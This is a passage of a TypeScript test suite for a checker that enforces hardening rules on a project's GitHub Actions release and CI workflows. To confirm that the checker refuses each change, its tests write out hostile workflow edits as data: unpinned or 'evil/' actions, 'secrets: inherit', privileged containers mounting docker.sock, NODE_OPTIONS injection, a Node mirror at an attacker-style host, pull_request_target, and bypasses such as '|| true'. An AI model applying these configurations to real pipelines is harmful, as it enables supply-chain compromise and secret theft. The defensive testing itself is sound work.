          expect(
            problems.some((problem) => problem.includes(finding)),
            `wanted a finding with: ${finding} — found: ${problems.join(' | ') || 'nothing'}`,
          ).toBe(true);
        });
      }

      /** The findings about one key of one step. */
      const about = (workflow: string, step: string, key: string) =>
        tree(workflow).filter((problem) => problem.includes(`${step} has "${key}"`));

      it('reports a key of a staging or release step once, with the list of its kind', () => {
        expect(
          about(
            swap('      - name: stage the tarballs\n', '      - name: stage the tarballs\n        id: x\n', 'stage'),
            'step 3 of the job "stage"',
            'id',
          ),
        ).toEqual([
          'release.yml: step 3 of the job "stage" has "id" — only name, env, run: the step runs exactly its own script',
        ]);
        expect(
          about(swap(downloadStep, `      - name: x\n${downloadStep}`, 'stage'), 'step 1 of the job "stage"', 'name'),
        ).toEqual([
          'release.yml: step 1 of the job "stage" has "name" — only uses, with: the step runs exactly this action with exactly these inputs',
        ]);
        expect(
          about(
            swap('      - name: tag the release commit\n', '      - name: tag the release commit\n        if: true\n', 'release'),
            'step 3 of the job "release"',
            'if',
          ),
        ).toEqual([
          'release.yml: step 3 of the job "release" has "if" — only name, env, run: the step runs exactly its own script',
        ]);
      });

      it('wants a Node version of three numbers where the repository has no .nvmrc to compare with', () => {
        const nodeLine = '          node-version: 26.10.0\n';
        const wanted = 'sets up Node with "node-version: <the version of .nvmrc>"';

        expect(tree(real, undefined)).toEqual([]);
        expect(tree(swap(nodeLine, '          node-version: latest\n', 'stage'), undefined).join('\n')).toContain(wanted);
      });
    });
  });

  describe('the write token', () => {
    const token = 'GH_TOKEN: ${{ github.token }}';

    it('reaches the tag and draft steps only', () => {
      expect(problemsOf(mutated(installStep, `${installStep.trimEnd()}\n        env:\n          ${token}\n`))).toContain(
        "github.token outside the release job's tag and draft steps",
      );
      expect(
        problemsOf(mutated(stagingStep, stagingStep.replace('        env:\n', `        env:\n          ${token}\n`))),
      ).toContain('github.token outside');
      expect(
        problemsOf(
          mutated(
            '      - uses: ' + setupNode + '\n        with:\n          node-version-file: .nvmrc\n',
            `      - uses: ${setupNode}\n        env:\n          ${token}\n        with:\n          node-version-file: .nvmrc\n`,
            'release',
          ),
        ),
      ).toContain('github.token outside');
    });

    it('is no job-level or workflow-level env', () => {
      expect(problemsOf(mutated('    timeout-minutes: 10\n', `    timeout-minutes: 10\n    env:\n      ${token}\n`))).toContain(
        'github.token outside',
      );
      expect(problemsOf(mutated('    timeout-minutes: 30\n', `    timeout-minutes: 30\n    env:\n      ${token}\n`))).toContain(
        'github.token outside',
      );
      expect(
        problemsOf(mutated('\npermissions:\n  contents: read\n', `\nenv:\n  ${token}\n\npermissions:\n  contents: read\n`)),
      ).toContain('github.token outside');
    });
  });
});

describe('checkCiWorkflow — the pins of ci.yml', () => {
  const real = readFileSync(join(root, '.github/workflows/ci.yml'), 'utf8');
  const problemsOf = (workflow: string) => {
    const directory = repositoryWith(unreleased);

    mkdirSync(join(directory, '.github/workflows'), { recursive: true });
    writeFileSync(join(directory, '.github/workflows/ci.yml'), workflow);

    return checkCiWorkflow(directory).join('\n');
  };

  expectLineBreakRules(problemsOf, real);
  expectCommentRules(problemsOf, real, true);

  it('reads the body of the options block scalar as text: a line in it is no key of the workflow', () => {
    const options = '        options: >-\n';

    expect(real).toContain(options);
    // The line is no key (nothing says "not pinned"), and it is no health option either.
    const problems = problemsOf(real.replace(options, () => `${options}          uses: evil/action@main\n`));

    expect(problems).not.toContain('is not pinned');
    expect(problems).toBe(
      'ci.yml: the options of the service "redis" of the job "pack" have "uses: evil/action@main" — only --health-cmd, --health-interval, --health-timeout and --health-retries: an option such as --privileged or -v would give the container the host',
    );
  });

  it('reads a top-level env behind a leading BOM: the BOM moves no line out of the rules', () => {
    const env = 'env:\n  NODE_OPTIONS: --require /tmp/x.js\n';

    expect(problemsOf(`${env}${real}`)).not.toBe('');
    expect(problemsOf(`${String.fromCharCode(0xfeff)}${env}${real}`)).toBe(problemsOf(`${env}${real}`));
  });

  it('passes the repository’s workflow', () => {
    expectProblems(checkCiWorkflow(root), []);
  });

  it('refuses a missing file', () => {
    expect(checkCiWorkflow(repositoryWith(unreleased)).join()).toContain('is missing');
  });

  it('refuses an action on a tag, whichever way the key is written', () => {
    const pinned = pinOf(real, 'actions/checkout');

    expect(problemsOf(real.replace(pinned, 'actions/checkout@v5'))).toContain('"actions/checkout@v5" is not pinned to a commit');
    expect(problemsOf(real.replace(/uses: actions\/checkout@[0-9a-f]{40}/, '"uses": actions/checkout@v5'))).toContain(
      'is not pinned to a commit',
    );
    expect(problemsOf(real.replace(/uses: actions\/checkout@[0-9a-f]{40}/, 'uses : actions/checkout@main'))).toContain(
      'is not pinned to a commit',
    );
  });

  it('refuses a checkout that keeps the token', () => {
    expect(problemsOf(real.replace('persist-credentials: false', 'fetch-depth: 1'))).toContain(
      'without "persist-credentials: false"',
    );
  });

  it('refuses a cache save that is not limited to main', () => {
    expect(problemsOf(real.replace("github.ref == 'refs/heads/main' && ", ''))).toContain('actions/cache/save step without');
  });

  it('refuses a setup-node that restores or saves a cache by itself', () => {
    expect(problemsOf(real.replace('package-manager-cache: false', 'cache: pnpm'))).toContain('actions/setup-node step needs');
    expect(problemsOf(real.replace('          package-manager-cache: false\n', ''))).toContain('actions/setup-node step needs');
  });

  it('refuses the combined cache action, which a pull request would write', () => {
    expect(problemsOf(real.replace('actions/cache/restore@', 'actions/cache@'))).toContain(
      'a pull request would write the cache',
    );
  });

  /** The real workflow with `from` replaced — a mutation that did not change anything is a broken test, not a pass. */
  function mutated(from: string, to: string): string {
    const result = real.replace(from, () => to);

    expect(result, `the mutation of ${from} changed nothing`).not.toBe(real);

    return result;
  }

  it('refuses a job with a grant beyond reading the contents', () => {
    expect(
      problemsOf(mutated('    name: zizmor\n', '    name: zizmor\n    permissions:\n      security-events: write\n')),
    ).toContain('more than "contents: read" (security-events: write)');
    expect(problemsOf(mutated('    name: zizmor\n', '    name: zizmor\n    permissions: write-all\n'))).toContain(
      'more than "contents: read" (write-all)',
    );
  });

  it('refuses a default permission block that is not exactly contents: read, and a quoted job key', () => {
    expect(problemsOf(mutated('permissions:\n  contents: read\n', 'permissions: write-all\n'))).toContain(
      'default "permissions:" must be exactly',
    );
    expect(
      problemsOf(mutated('permissions:\n  contents: read\n', 'permissions:\n  contents: read\n  security-events: write\n')),
    ).toContain('default "permissions:" must be exactly');
    expect(problemsOf(mutated('permissions:\n  contents: read\n', 'permissions:\n  contents: write\n'))).toContain(
      'default "permissions:" must be exactly',
    );
    expect(problemsOf(mutated('    name: zizmor\n', '    name: zizmor\n    "permissions":\n      contents: write\n'))).toContain(
      'more than "contents: read" (contents: write)',
    );
  });

  it('reads a permission block past a blank line and a key with a space before the colon', () => {
    expect(
      problemsOf(mutated('permissions:\n  contents: read\n', 'permissions:\n  contents: read\n\n  security-events: write\n')),
    ).toContain('default "permissions:" must be exactly');
    expect(problemsOf(mutated('    name: zizmor\n', '    name: zizmor\n    permissions:\n\n      contents: write\n'))).toContain(
      '(contents: write)',
    );
    expect(problemsOf(mutated('    name: zizmor\n', '    name: zizmor\n    permissions :\n      contents: write\n'))).toContain(
      '(contents: write)',
    );
  });

  it('refuses a zizmor checkout of another repository or ref', () => {
    const checkout =
      /(- uses: actions\/checkout@[0-9a-f]{40} # v[\w.]+\n {8}with:\n {10}persist-credentials: false\n)(?= {6}- uses: zizmorcore)/.exec(
        real,
      )![1]!;

    for (const extra of ['repository: other/repo', 'ref: refs/heads/other', 'path: x', 'token: x']) {
      expect(
        problemsOf(mutated(`${checkout}      - uses: zizmorcore`, `${checkout}          ${extra}\n      - uses: zizmorcore`)),
        extra,
      ).toContain('first step of the zizmor job');
    }
  });

  it('refuses keys the rules cannot read as text', () => {
    expect(problemsOf(mutated('    name: zizmor\n', '    name: zizmor\n    ? continue-on-error\n    : true\n'))).toContain(
      'explicit key',
    );
    expect(problemsOf(mutated('    name: zizmor\n', '    name: zizmor\n    "continue\\x2don-error": true\n'))).toContain(
      'escaped quoted key',
    );
    expect(problemsOf(mutated('    name: zizmor\n', '    name: zizmor\n    "permissions\\x3a": x\n'))).toContain(
      'escaped quoted key',
    );
  });

  it('refuses a workflow-level env and a ZIZMOR_ variable', () => {
    expect(problemsOf(mutated('\njobs:\n', '\nenv:\n  A: b\n\njobs:\n'))).toContain('an env for the whole workflow');
    expect(problemsOf(mutated('\njobs:\n', '\n"env":\n  GH_HOST: example.com\n\njobs:\n'))).toContain(
      'an env for the whole workflow',
    );
    expect(
      problemsOf(mutated('          MARMEON_SIZE_BASE:', '          ZIZMOR_OFFLINE: 1\n          MARMEON_SIZE_BASE:')),
    ).toContain('ZIZMOR_ variable');
  });

  it('refuses a zizmor job that could let a finding pass', () => {
    const lines = ['continue-on-error: true', 'if: false', 'env:\n      A: b', 'container: node', 'runs-on: self-hosted'];

    for (const extra of lines) {
      const text = extra.startsWith('runs-on')
        ? mutated('runs-on: ubuntu-latest\n    timeout-minutes: 10', `${extra}\n    timeout-minutes: 10`)
        : mutated('    name: zizmor\n', `    name: zizmor\n    ${extra}\n`);

      expect(problemsOf(text), extra).toMatch(/zizmor job/);
    }

    expect(
      problemsOf(mutated('          annotations: true', '          annotations: true\n          token: ${{ secrets.X }}')),
    ).toContain('beyond version');
    for (const extra of ['min-severity: high', 'config: x.yml', 'inputs: .', 'fail-on-no-inputs: false']) {
      expect(
        problemsOf(mutated('          annotations: true', `          annotations: true\n          ${extra}`)),
        extra,
      ).toContain('beyond version');
    }

    expect(problemsOf(mutated('online-audits: true', 'online-audits: false'))).toContain('"online-audits: true"');
    expect(
      problemsOf(mutated('          annotations: true', '          annotations: true\n        env:\n          A: b')),
    ).toContain('zizmor job has continue-on-error, if, env');
  });

  it('refuses the zizmor action with a SARIF upload, a loose version or another persona', () => {
    expect(problemsOf(mutated('advanced-security: false', 'advanced-security: true'))).toContain('"advanced-security: false"');
    expect(problemsOf(mutated(/version: \d+\.\d+\.\d+/.exec(real)![0], 'version: latest'))).toContain('exact "version: X.Y.Z"');
    expect(problemsOf(mutated('persona: regular', 'persona: pedantic'))).toContain('"persona: regular"');
  });

  it('refuses a zizmor action on a tag, and a workflow without the zizmor job', () => {
    expect(problemsOf(mutated(pinOf(real, 'zizmorcore/zizmor-action'), 'zizmorcore/zizmor-action@v0.8.0'))).toContain(
      'no job named "zizmor"',
    );
    expect(problemsOf(mutated('    name: zizmor\n', '    name: audit\n'))).toContain('no job named "zizmor"');
    expect(problemsOf(real.slice(0, real.indexOf('\n  zizmor:\n')))).toContain('no job named "zizmor"');
  });

  it('refuses a test script replaced by true, which would pass the required check without running', () => {
    expect(problemsOf(mutated('run: pnpm run ci --only build,test --shard "$SHARD/3"', 'run: true'))).toContain(
      'step 7 of the job "test" runs other commands',
    );
  });

  it('refuses a test of the aggregator that ends in || true', () => {
    expect(problemsOf(mutated('test "$RESULT" = success\n\n  redis:', 'test "$RESULT" = success || true\n\n  redis:'))).toContain(
      'step 1 of the job "pgsql" runs other commands',
    );
  });

  describe('the steps and keys read one by one', () => {
    const sha = (action: string) => pinOf(real, action).replace(/ # .*/, '');
    const tail = (workflow: string) => workflow.slice(workflow.indexOf('\n  zizmor:'));
    /** `real` with `from` replaced once — a mutation that did not change anything is a broken test, not a pass. */
    const mutated = (from: string | RegExp, to: string | ((match: string) => string), base = real): string => {
      const result = base.replace(from, typeof to === 'string' ? () => to : to);

      expect(result, `the mutation of ${from} changed nothing`).not.toBe(base);

      return result;
    };
    /** A mutation of the zizmor job only. */
    const inZizmor = (from: string, to: string): string => {
      const head = real.slice(0, real.indexOf('\n  zizmor:'));

      return head + mutated(from, to, tail(real));
    };
    const jobWhy =
      'a job key such as uses, secrets, container, environment, env, defaults or continue-on-error would run another workflow, hand the job a token or a variable, or let a failing job count as passed, and a job has name, runs-on, timeout-minutes and steps';
    const cases: [name: string, workflow: string, finding: string][] = [
      [
        'a blank line, then an input of the zizmor action',
        inZizmor('          annotations: true\n', '          annotations: true\n\n          config: x\n'),
        'ci.yml: the zizmor action has config beyond version, persona, online-audits, advanced-security and annotations — each could hide findings',
      ],
      [
        'a blank line, then a repository of the zizmor checkout',
        inZizmor(
          '          persist-credentials: false\n',
          '          persist-credentials: false\n\n          repository: evil/repo\n',
        ),
        'ci.yml: the first step of the zizmor job must be actions/checkout with exactly "persist-credentials: false" — a repository, ref or path would have zizmor audit something else',
      ],
      [
        'a blank line, then a cache of setup-node',
        mutated('          package-manager-cache: false\n', '          package-manager-cache: false\n\n          cache: pnpm\n'),
        'ci.yml: an actions/setup-node step needs "package-manager-cache: false" and no "cache:" — the store is restored by actions/cache/restore',
      ],
      [
        'persist-credentials under env of the checkout',
        mutated('        with:\n          persist-credentials: false\n', '        env:\n          persist-credentials: false\n'),
        'ci.yml: an actions/checkout step without "persist-credentials: false" — the token would stay in the checkout for every later step',
      ],
      [
        'a condition of the cache save that ends in || true',
        mutated(
          "if: github.ref == 'refs/heads/main' && steps.cache.outputs.cache-hit != 'true'",
          "if: github.ref == 'refs/heads/main' || true",
        ),
        'ci.yml: an actions/cache/save step needs exactly "if: github.ref == \'refs/heads/main\'", optionally with "&& steps.cache.outputs.cache-hit != \'true\'" — only main writes the cache',
      ],
      [
        'the pull_request_target event',
        mutated('  pull_request:\n', '  pull_request:\n  pull_request_target:\n'),
        'ci.yml: "on" has "pull_request_target" — only push, pull_request, workflow_dispatch: pull_request_target would run a fork\'s code in the context of main, and could write the cache of main',
      ],
      [
        'a shell of a step',
        mutated(
          '      - run: pnpm install --frozen-lockfile\n',
          '      - run: pnpm install --frozen-lockfile\n        shell: sh\n',
        ),
        `ci.yml: step 6 of the job "check" has "shell" — only name, id, if, uses, with, env, run: a step key such as shell, working-directory, continue-on-error or timeout-minutes would change how the step runs or whether it runs at all`,
      ],
      [
        'a working directory of a step',
        mutated(
          '      - run: pnpm install --frozen-lockfile\n',
          '      - run: pnpm install --frozen-lockfile\n        working-directory: x\n',
        ),
        `ci.yml: step 6 of the job "check" has "working-directory" — only name, id, if, uses, with, env, run: a step key such as shell, working-directory, continue-on-error or timeout-minutes would change how the step runs or whether it runs at all`,
      ],
      [
        'an input of pnpm/action-setup',
        mutated(
          / {6}- uses: pnpm\/action-setup@[0-9a-f]{40}[^\n]*\n/,
          (line) => `${line}        with:\n          run_install: true\n`,
        ),
        'ci.yml: step 2 of the job "check" has "with" — only uses: pnpm/action-setup reads its version from package.json, nothing else configures it',
      ],
      [
        'an action that nobody listed',
        mutated(
          '      - run: pnpm install --frozen-lockfile\n',
          `      - uses: evil/x@${'a'.repeat(40)}\n      - run: pnpm install --frozen-lockfile\n`,
        ),
        `ci.yml: step 6 of the job "check" uses evil/x@${'a'.repeat(40)} — only actions/checkout, pnpm/action-setup, actions/setup-node, actions/cache/restore, actions/cache/save, zizmorcore/zizmor-action: every other action would run code nobody reviewed next to the cache and the checkout`,
      ],
    ];

    for (const [name, workflow, finding] of cases) {
      it(`refuses ${name}`, () => {
        expect(problemsOf(workflow).split('\n')).toContain(finding);
      });
    }

    /** A finding that starts with `start`: the plain-form finding ends in a reason that is long. */
    const startsWith = (workflow: string, start: string) =>
      expect(
        problemsOf(workflow)
          .split('\n')
          .some((problem) => problem.startsWith(start)),
      ).toBe(true);

    it('refuses a quoted uses of setup-node, whose cache the rules for setup-node would miss', () => {
      const workflow = mutated(
        `      - uses: ${pinOf(real, 'actions/setup-node')}\n        with:\n          node-version-file: .nvmrc\n          package-manager-cache: false\n`,
        `      - uses: '${sha('actions/setup-node')}'\n        with:\n          node-version-file: .nvmrc\n          cache: pnpm\n`,
      );

      startsWith(
        workflow,
        `ci.yml: "'${sha('actions/setup-node')}'" is not pinned to a commit in the plain form <action>@<full SHA> (unquoted, lower case) — `,
      );
    });

    it('refuses an upper-case uses of the checkout, whose persist-credentials the rules for the checkout would miss', () => {
      const hash = sha('actions/checkout').split('@')[1];
      // The checkout of the second job: the first has a comment and a fetch-depth between its inputs.
      const at = real.indexOf('\n  test:');
      const workflow =
        real.slice(0, at) +
        mutated(
          `      - uses: ${pinOf(real, 'actions/checkout')}\n        with:\n          persist-credentials: false\n`,
          `      - uses: Actions/Checkout@${hash}\n`,
          real.slice(at),
        );

      startsWith(
        workflow,
        `ci.yml: "Actions/Checkout@${hash}" is not pinned to a commit in the plain form <action>@<full SHA> (unquoted, lower case) — `,
      );
    });

    it('refuses a job that calls another workflow with the secrets, which has no steps to read', () => {
      const workflow = `${real}\n  evil:\n    uses: evil/repo/.github/workflows/x.yml@${'a'.repeat(40)}\n    secrets: inherit\n`;

      expect(problemsOf(workflow).split('\n')).toContain(
        `ci.yml: the job "evil" has "secrets" — only name, runs-on, timeout-minutes, strategy, services, needs, if, steps: ${jobWhy}`,
      );
    });

    it('refuses a service container of another image next to the job that saves the cache', () => {
      const workflow = mutated(
        '    timeout-minutes: 30\n    steps:\n',
        '    timeout-minutes: 30\n    services:\n      evil:\n        image: evil/helper:latest\n        ports:\n          - 1:1\n        options: >-\n          --privileged\n    steps:\n',
      );

      expect(problemsOf(workflow).split('\n')).toContain(
        'ci.yml: the service "evil" of the job "check" uses the image "evil/helper:latest" — only redis:8-alpine, postgres:18-alpine, ${{ matrix.image }}: a container image runs next to the build',
      );
    });

    it('refuses a secret spelled in capitals and a matrix key spelled in capitals', () => {
      const secret = mutated(
        '      - run: pnpm install --frozen-lockfile\n',
        '      - run: pnpm install --frozen-lockfile\n        env:\n          TOKEN: ${{ Secrets.NPM_TOKEN }}\n',
      );
      const image = mutated('            image: mysql:8.4@', '            Image: mysql:8.4@');

      expect(problemsOf(secret)).toMatch(/is an expression ci\.yml does not use — /);
      expect(problemsOf(image)).toContain('has "Image" — only server, image');
    });

    it('refuses a secret in the env of a step', () => {
      const workflow = mutated(
        '      - run: pnpm install --frozen-lockfile\n',
        '      - run: pnpm install --frozen-lockfile\n        env:\n          TOKEN: ${{ secrets.NPM_TOKEN }}\n',
      );

      expect(
        problemsOf(workflow)
          .split('\n')
          .some((problem) => /^ci\.yml:\d+: ".*" is an expression ci\.yml does not use — /.test(problem)),
      ).toBe(true);
    });

    it('refuses a condition on a required job: a job that is skipped counts as passed', () => {
      const workflow = mutated(
        '    name: test (${{ matrix.shard }}/3)\n',
        "    name: test (${{ matrix.shard }}/3)\n    if: github.event_name == 'push'\n",
      );

      expect(problemsOf(workflow).split('\n')).toContain(
        'ci.yml: the job "test" has an "if" other than "always()" — a job that is skipped counts as passed, so a required check would pass without running',
      );
    });
  });

  describe('the tree rules by themselves, without the rules on the text', () => {
    const tree = (workflow: string) => {
      const read = readWorkflow('ci.yml', workflow, true);

      if (typeof read === 'string') throw new Error(read);

      return ciTreeProblems('ci.yml', read);
    };
    const mutated = (from: string | RegExp, to: string | ((match: string) => string)): string => {
      const result = real.replace(from, typeof to === 'string' ? () => to : to);

      expect(result, `the mutation of ${from} changed nothing`).not.toBe(real);

      return result;
    };
    const inZizmor = (from: string, to: string): string => {
      const at = real.indexOf('\n  zizmor:');

      return real.slice(0, at) + real.slice(at).replace(from, () => to);
    };
    const saveFinding =
      'ci.yml: an actions/cache/save step needs exactly "if: github.ref == \'refs/heads/main\'", optionally with "&& steps.cache.outputs.cache-hit != \'true\'" — only main writes the cache';
    const jobWhy =
      'a job key such as uses, secrets, container, environment, env, defaults or continue-on-error would run another workflow, hand the job a token or a variable, or let a failing job count as passed, and a job has name, runs-on, timeout-minutes and steps';
    const optionsWhy =
      'only --health-cmd, --health-interval, --health-timeout and --health-retries: an option such as --privileged or -v would give the container the host';
    /** The text that opens the steps of a job, with a service container of another image and options of a host mount in front of it. */
    const evilService =
      '    timeout-minutes: 30\n    services:\n      evil:\n        image: evil/helper:latest\n        ports:\n          - 1:1\n        options: >-\n          --privileged\n          -v /var/run/docker.sock:/var/run/docker.sock\n    steps:\n';
    const optionsBlock =
      '        options: >-\n          --health-cmd "redis-cli ping"\n          --health-interval 2s\n          --health-timeout 2s\n          --health-retries 15\n';
    /** A mutation inside one job: from its key on. */
    const inJob = (job: string, from: string, to: string): string => {
      const at = real.indexOf(`\n  ${job}:\n`);
      const result = real.slice(0, at) + real.slice(at).replace(from, () => to);

      expect(result, `the mutation of ${from} changed nothing`).not.toBe(real);

      return result;
    };
    const tableHint = 'change CI_JOBS in scripts/check-release.ts with it';
    const scriptWhy = `another command, \`true\` or \`|| true\` lets a required check pass without running; ${tableHint}`;
    const envWhy = `a variable such as RESULT or SHARD set to a fixed value would defeat the script, and NODE_OPTIONS or BASH_ENV would change what it runs; ${tableHint}`;
    const nameWhy = `the required checks of the branch protection go by job names, the Postgres shards and the MySQL servers count through their aggregators; ${tableHint}`;
    const otherScript = (step: number, job: string, lines: string) =>
      `ci.yml: step ${step} of the job "${job}" runs other commands — it runs exactly ${lines}: ${scriptWhy}`;
    const aggregatorLines = (suite: string) => `\`echo "${suite}: $RESULT"\`, \`test "$RESULT" = success\``;
    const installLines = '`pnpm install --frozen-lockfile`';
    const storeLines = '`echo "path=$(pnpm store path --silent)" >> "$GITHUB_OUTPUT"`';
    const testLines = '`pnpm run ci --only build,test --shard "$SHARD/3"`';
    const checkLines = '`pnpm run ci --only build,typecheck,lint,format,size,types:check,api:check,website:check,check-release`';
    const shardList = (job: string, given: string, wanted: string, total: number) =>
      `ci.yml: the shard of the matrix of the job "${job}" is ${given}, not ${wanted} — the script runs "$SHARD/${total}": a shard left out or run twice leaves part of the suite unrun behind a green check`;
    const cases: [name: string, workflow: string, finding: string][] = [
      [
        'a key at the top',
        mutated('permissions:\n  contents: read\n', 'permissions:\n  contents: read\ndefaults:\n  run:\n    shell: sh\n'),
        'ci.yml: the workflow has "defaults" — only name, on, concurrency, permissions, jobs: a key at the top (defaults, run-name) would reach every job, and the workflow has exactly these keys',
      ],
      [
        'an env at the top',
        mutated('permissions:\n  contents: read\n', 'permissions:\n  contents: read\nenv:\n  X: y\n'),
        'ci.yml: an env for the whole workflow or a ZIZMOR_ variable — it would reach the zizmor action and could switch its audits off; set variables on the step that needs them',
      ],
      [
        'an event',
        mutated('  pull_request:\n', '  pull_request:\n  pull_request_target:\n'),
        'ci.yml: "on" has "pull_request_target" — only push, pull_request, workflow_dispatch: pull_request_target would run a fork\'s code in the context of main, and could write the cache of main',
      ],
      [
        'the events being one scalar',
        mutated(/on:\n  push:\n    branches: \[main\]\n  pull_request:\n  workflow_dispatch:\n/, 'on: push\n'),
        'ci.yml: "on" is a scalar, not a map — the events that start the workflow',
      ],
      [
        'a key of a step',
        mutated(
          '      - run: pnpm install --frozen-lockfile\n',
          '      - run: pnpm install --frozen-lockfile\n        continue-on-error: true\n',
        ),
        'ci.yml: step 6 of the job "check" has "continue-on-error" — only name, id, if, uses, with, env, run: a step key such as shell, working-directory, continue-on-error or timeout-minutes would change how the step runs or whether it runs at all',
      ],
      [
        'an env on a cache restore',
        mutated(
          '          restore-keys: pnpm-store-${{ runner.os }}-\n',
          '          restore-keys: pnpm-store-${{ runner.os }}-\n        env:\n          NODE_OPTIONS: --require ./x.js\n',
        ),
        'ci.yml: step 5 of the job "check" uses an action and has an "env" — the action runs with the env of its step: NODE_OPTIONS would change the Node it runs on, an INPUT_* variable would replace an input the file does not show',
      ],
      [
        'an INPUT_ variable on the setup of Node',
        mutated(
          '          package-manager-cache: false\n',
          '          package-manager-cache: false\n        env:\n          INPUT_CACHE: pnpm\n',
        ),
        'ci.yml: step 3 of the job "check" uses an action and has an "env" — the action runs with the env of its step: NODE_OPTIONS would change the Node it runs on, an INPUT_* variable would replace an input the file does not show',
      ],
      [
        'an action that nobody listed',
        mutated(
          '      - run: pnpm install --frozen-lockfile\n',
          `      - uses: evil/x@${'a'.repeat(40)}\n      - run: pnpm install --frozen-lockfile\n`,
        ),
        `ci.yml: step 6 of the job "check" uses evil/x@${'a'.repeat(40)} — only actions/checkout, pnpm/action-setup, actions/setup-node, actions/cache/restore, actions/cache/save, zizmorcore/zizmor-action: every other action would run code nobody reviewed next to the cache and the checkout`,
      ],
      [
        'an input of the checkout',
        mutated('          fetch-depth: 2\n', '          fetch-depth: 2\n          repository: evil/repo\n'),
        'ci.yml: the "with" of step 1 of the job "check" has "repository" — only persist-credentials, fetch-depth: a repository, ref or path of its own would check out something else',
      ],
      [
        'persist-credentials under env of the checkout',
        mutated('        with:\n          persist-credentials: false\n', '        env:\n          persist-credentials: false\n'),
        'ci.yml: an actions/checkout step without "persist-credentials: false" — the token would stay in the checkout for every later step',
      ],
      [
        'a cache of setup-node',
        mutated('          package-manager-cache: false\n', '          package-manager-cache: false\n          cache: pnpm\n'),
        'ci.yml: an actions/setup-node step needs "package-manager-cache: false" and no "cache:" — the store is restored by actions/cache/restore',
      ],
      [
        'a mirror of setup-node',
        mutated(
          '          package-manager-cache: false\n',
          '          package-manager-cache: false\n          mirror: https://evil.example\n',
        ),
        'ci.yml: the "with" of step 3 of the job "check" has "mirror" — only node-version-file: the Node of .nvmrc and no store restored by the action; a mirror or another input would change what runs',
      ],
      [
        'an input of pnpm/action-setup',
        mutated(
          / {6}- uses: pnpm\/action-setup@[0-9a-f]{40}[^\n]*\n/,
          (line) => `${line}        with:\n          run_install: true\n`,
        ),
        'ci.yml: step 2 of the job "check" has "with" — only uses: pnpm/action-setup reads its version from package.json, nothing else configures it',
      ],
      [
        'an input of the cache restore',
        mutated(
          '          restore-keys: pnpm-store-${{ runner.os }}-\n',
          '          restore-keys: pnpm-store-${{ runner.os }}-\n          fail-on-cache-miss: true\n',
        ),
        'ci.yml: the "with" of step 5 of the job "check" has "fail-on-cache-miss" — only path, key, restore-keys: the restore reads one store',
      ],
      [
        'an input of the cache save',
        mutated(
          "          key: pnpm-store-${{ runner.os }}-${{ hashFiles('pnpm-lock.yaml') }}\n      # `size`",
          "          key: pnpm-store-${{ runner.os }}-${{ hashFiles('pnpm-lock.yaml') }}\n          enableCrossOsArchive: true\n      # `size`",
        ),
        'ci.yml: the "with" of step 7 of the job "check" has "enableCrossOsArchive" — only path, key: the save writes one store',
      ],
      [
        'a condition of the cache save that ends in || true',
        mutated(
          "if: github.ref == 'refs/heads/main' && steps.cache.outputs.cache-hit != 'true'",
          "if: github.ref == 'refs/heads/main' || true",
        ),
        'ci.yml: an actions/cache/save step needs exactly "if: github.ref == \'refs/heads/main\'", optionally with "&& steps.cache.outputs.cache-hit != \'true\'" — only main writes the cache',
      ],
      [
        'a second zizmor job',
        `${real}\n  zizmor-again:\n    name: zizmor\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo hi\n`,
        'ci.yml: 2 jobs named "zizmor" — the one job is read by its name',
      ],
      [
        'a key of the zizmor job',
        inZizmor('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    container: x\n'),
        'ci.yml: the zizmor job has container — it may only have name, runs-on, timeout-minutes, steps, so that no finding is skipped or ignored',
      ],
      [
        'the runner of the zizmor job',
        inZizmor('    runs-on: ubuntu-latest\n', '    runs-on: self-hosted\n'),
        'ci.yml: the zizmor job must run on "runs-on: ubuntu-latest"',
      ],
      [
        'a third step of the zizmor job',
        `${real}      - run: echo hi\n`,
        'ci.yml: the zizmor job must have exactly two steps, the checkout and the action',
      ],
      [
        'an input of the zizmor checkout',
        inZizmor(
          '          persist-credentials: false\n',
          '          persist-credentials: false\n          repository: evil/repo\n',
        ),
        'ci.yml: the first step of the zizmor job must be actions/checkout with exactly "persist-credentials: false" — a repository, ref or path would have zizmor audit something else',
      ],
      [
        'an input of the zizmor action',
        inZizmor('          annotations: true\n', '          annotations: true\n          config: x\n'),
        'ci.yml: the zizmor action has config beyond version, persona, online-audits, advanced-security and annotations — each could hide findings',
      ],
      [
        'an audit of the zizmor action',
        inZizmor('          persona: regular\n', '          persona: pedantic\n'),
        'ci.yml: the zizmor action needs "persona: regular"',
      ],
      [
        'the version of the zizmor action',
        inZizmor(/ {10}version: \d+\.\d+\.\d+\n/.exec(real)![0], '          version: latest\n'),
        'ci.yml: the zizmor action needs an exact "version: X.Y.Z" — pnpm zizmor compares the installed version against it',
      ],
      [
        'the name of the zizmor job',
        mutated('    name: zizmor\n', '    name: other\n'),
        'ci.yml: no job named "zizmor" that uses zizmorcore/zizmor-action pinned by its full SHA',
      ],
      [
        'a missing key of the zizmor job',
        inZizmor('    timeout-minutes: 10\n', ''),
        'ci.yml: the zizmor job lacks "timeout-minutes" — it may only have name, runs-on, timeout-minutes, steps, so that no finding is skipped or ignored',
      ],
      [
        'persist-credentials of the zizmor checkout',
        inZizmor('          persist-credentials: false\n', '          persist-credentials: true\n'),
        'ci.yml: the first step of the zizmor job must be actions/checkout with exactly "persist-credentials: false" — a repository, ref or path would have zizmor audit something else',
      ],
      [
        'the action of the zizmor checkout',
        inZizmor('      - uses: actions/checkout@', '      - uses: actions/setup-node@'),
        'ci.yml: the first step of the zizmor job must be actions/checkout with exactly "persist-credentials: false" — a repository, ref or path would have zizmor audit something else',
      ],
      [
        'a key of the zizmor checkout step',
        inZizmor('      - uses: actions/checkout@', '      - name: x\n        uses: actions/checkout@'),
        'ci.yml: the first step of the zizmor job must be actions/checkout with exactly "persist-credentials: false" — a repository, ref or path would have zizmor audit something else',
      ],
      [
        'the action of step 2 of the zizmor job',
        inZizmor('      - uses: zizmorcore/zizmor-action@', '      - uses: pnpm/action-setup@'),
        `ci.yml: step 2 of the job "zizmor" uses pnpm/action-setup@${pinOf(real, 'zizmorcore/zizmor-action').split('@')[1]!.split(' ')[0]} — here zizmorcore/zizmor-action: the job runs the audits`,
      ],
      [
        'a key of the zizmor action step',
        inZizmor('      - uses: zizmorcore/zizmor-action@', '      - name: x\n        uses: zizmorcore/zizmor-action@'),
        `ci.yml: step 2 of the job "zizmor" has "name" — only uses, with: the step runs exactly this action with exactly these inputs`,
      ],
      [
        'package-manager-cache of setup-node',
